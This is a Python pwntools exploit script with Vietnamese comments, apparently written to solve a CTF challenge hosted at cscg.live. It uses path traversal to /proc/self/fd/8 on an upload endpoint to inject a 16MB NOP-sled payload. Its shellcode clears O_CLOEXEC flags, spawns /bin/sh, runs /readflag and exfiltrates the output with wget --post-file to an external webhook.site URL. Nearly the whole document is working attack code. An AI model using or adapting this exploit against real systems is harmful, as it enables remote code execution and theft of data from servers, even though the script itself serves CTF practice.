from pwn import *
import requests

context.arch = 'amd64'
context.os = 'linux'

# 1. Đặt Webhook của bạn
WEBHOOK_URL = "http://webhook.site/bccf6b4f-a7ed-48b7-8628-995a8e6d6d1e"

# 2. Đặt link của server CTF (nhớ thêm /upload vào cuối)
TARGET_URL = "https://c3kgmmungyceg7ylxa3cjlgm76-8080-dotnett-hier.challenge.cscg.live/upload"

print("[*] Đang biên dịch Shellcode...")

# Mã lệnh gọi readflag và bắn ra webhook
cmd = f"""
/readflag > /tmp/f
wget --post-file=/tmp/f {WEBHOOK_URL} 2>/dev/null
"""

# Assembly xoá cờ O_CLOEXEC để giữ mạng
asm_code = f"""
xor rdi, rdi
clear_loop:
    cmp rdi, 256
    jg exec_shell
    push rdi
    mov rax, 72         /* syscall fcntl */
    mov rsi, 2          /* F_SETFD */
    xor rdx, rdx        /* Xoá cờ */
    syscall
    pop rdi
    inc rdi
    jmp clear_loop

exec_shell:
"""
# Gắn shell
asm_code += shellcraft.execve('/bin/sh', ['sh', '-c', cmd], {'PATH': '/bin:/usr/bin'})
shellcode = asm(asm_code)

# Tạo bom Micro-Sled 16MB
block = b'\x90' * 16 + shellcode
payload = block * (16 * 1024 * 1024 // len(block))

print(f"[*] Đang truyền tải 16MB Payload qua đường truyền HTTPS...")
print("[*] Cứ bình tĩnh chờ đợi, bắn qua mạng internet thật sẽ mất vài giây...")

try:
    # Tham số timeout tăng lên 15 giây để đề phòng mạng chậm
    r = requests.post(TARGET_URL, params={"path": "../proc/self/fd/8"}, data=payload, timeout=15)
    print(f"[-] Status: {r.status_code} - Ơ kìa, server chưa sập? Thử chạy lại nhé!")
except Exception as e:
    print(f"\n[+] TÍN HIỆU THÀNH CÔNG! Bị ngắt kết nối do Kestrel đã bị chiếm quyền: {e}")
    print("[!] PWNED! HÃY MỞ TRANG WEBHOOK LÊN NHẬN CỜ NGAY!")